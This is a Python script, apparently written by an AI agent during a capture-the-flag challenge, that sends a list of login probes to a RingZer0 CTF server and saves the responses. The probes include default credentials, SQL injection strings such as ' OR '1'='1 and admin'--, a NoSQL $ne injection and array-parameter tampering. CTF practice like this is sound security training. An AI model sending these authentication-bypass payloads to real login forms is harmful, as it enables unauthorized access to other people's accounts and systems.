#!/usr/bin/env python3
from pathlib import Path
from urllib.parse import urlencode
import re
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10309/"
OUT = Path(__file__).resolve().parent / "post_probes"
OUT.mkdir(exist_ok=True)

cases = [
    ("blank", "", ""),
    ("admin_admin", "admin", "admin"),
    ("admin_password", "admin", "password"),
    ("quote_user", "'", "x"),
    ("quote_pass", "admin", "'"),
    ("or1_user", "' OR '1'='1", "x"),
    ("or1_pass", "admin", "' OR '1'='1"),
    ("sql_comment_user", "admin'-- ", "x"),
    ("nosql_ne_user", "admin", '{"$ne": null}'),
    ("array_user", "username[]=admin", "password[]=x"),
]

def strip_tags(s: str) -> str:
    s = re.sub(r"<script.*?</script>", " ", s, flags=re.S | re.I)
    s = re.sub(r"<style.*?</style>", " ", s, flags=re.S | re.I)
    s = re.sub(r"<[^>]+>", " ", s)
    return re.sub(r"\s+", " ", s).strip()

for name, user, pw in cases:
    if name == "array_user":
        data = b"username[]=admin&password[]=x"
    else:
        data = urlencode({"username": user, "password": pw}).encode()
    req = urllib.request.Request(
        BASE,
        data=data,
        headers={
            "User-Agent": "Mozilla/5.0 codex-ctf-probe",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            body = r.read()
            status = r.status
            headers = dict(r.headers.items())
    except Exception as exc:
        print(f"{name}: ERROR {exc}")
        continue
    (OUT / f"{name}.body").write_bytes(body)
    (OUT / f"{name}.headers").write_text("\n".join(f"{k}: {v}" for k, v in headers.items()))
    text = strip_tags(body.decode("utf-8", "replace"))
    print(f"\n== {name} status={status} bytes={len(body)} set-cookie={headers.get('Set-Cookie')!r}")
    print(text[:1000])
